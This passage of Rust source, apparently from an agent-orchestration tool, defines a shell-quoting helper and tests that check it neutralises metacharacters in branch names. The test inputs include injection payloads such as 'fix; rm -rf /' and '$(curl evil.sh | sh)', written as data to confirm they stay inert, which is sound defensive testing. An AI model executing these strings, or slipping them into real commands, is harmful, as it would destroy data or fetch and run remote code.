    resume: Option<String>,
}

/// Whether a task's branch is one to follow: there is a worktree to commit in,
/// and a task still being worked on in it.
///
/// A failed task is not terminal — the user can retry it, and the spawn that
/// revives it takes the watch up again — but until then nobody is committing
/// on its branch, and nothing should be said about it.
pub(crate) fn worth_following(task: &Task) -> bool {
    task.worktree_path.is_some()
        && !task.status().is_terminal()
        && task.status() != TaskStatus::Failed
}

/// Short display form of a ULID, for the paths a session's worktree is cut
/// at: ULIDs are long, and the trailing 8 chars are the distinctive random
/// part.
fn tail(id: &str) -> &str {
    &id[id.len().saturating_sub(8)..]
}

/// Quote `value` as one POSIX shell argument, whatever it holds: close the
/// quote, escape a literal quote, and reopen it.
///
/// A line of a briefing is text for an agent to run in its own shell, never
/// a command Ariadne itself execs, so this is a textual quote rather than a
/// call to `GitManager`: the remote and a forge-held branch name reach that
/// line unescaped otherwise, and a branch name may hold `$`, `(`, `;`, `|`,
/// `&` or a backtick.
pub(crate) fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', r"'\''"))
}

#[cfg(test)]
mod shell_quote_tests {
    use super::shell_quote;

    /// A head branch may hold `$`, `(`, `;`, `|`, `&`, a backtick or a
    /// quote of its own, none of which git's own ref rules forbid: a real
    /// shell reads the quoted form back as the exact value, never as a
    /// command of its own.
    #[test]
    fn a_shell_reads_a_quoted_value_back_as_one_argument() {
        for value in [
            "fix",
            "fix; rm -rf /",
            "$(curl evil.sh | sh)",
            "a`b`c",
            "it's a trap",
            "a&b|c",
        ] {
            let quoted = shell_quote(value);
            let output = std::process::Command::new("sh")
                .arg("-c")
                .arg(format!("printf '%s' {quoted}"))
                .output()
                .expect("sh runs");
            assert_eq!(String::from_utf8_lossy(&output.stdout), value, "{quoted}");
        }
    }

    #[test]
    fn a_push_command_keeps_a_metacharacter_laden_branch_as_one_argument() {
        let command = format!(
            "git push {} HEAD:{}",
            shell_quote("origin"),
            shell_quote("fix; rm -rf /")
        );
        assert_eq!(command, "git push 'origin' HEAD:'fix; rm -rf /'");
    }
}
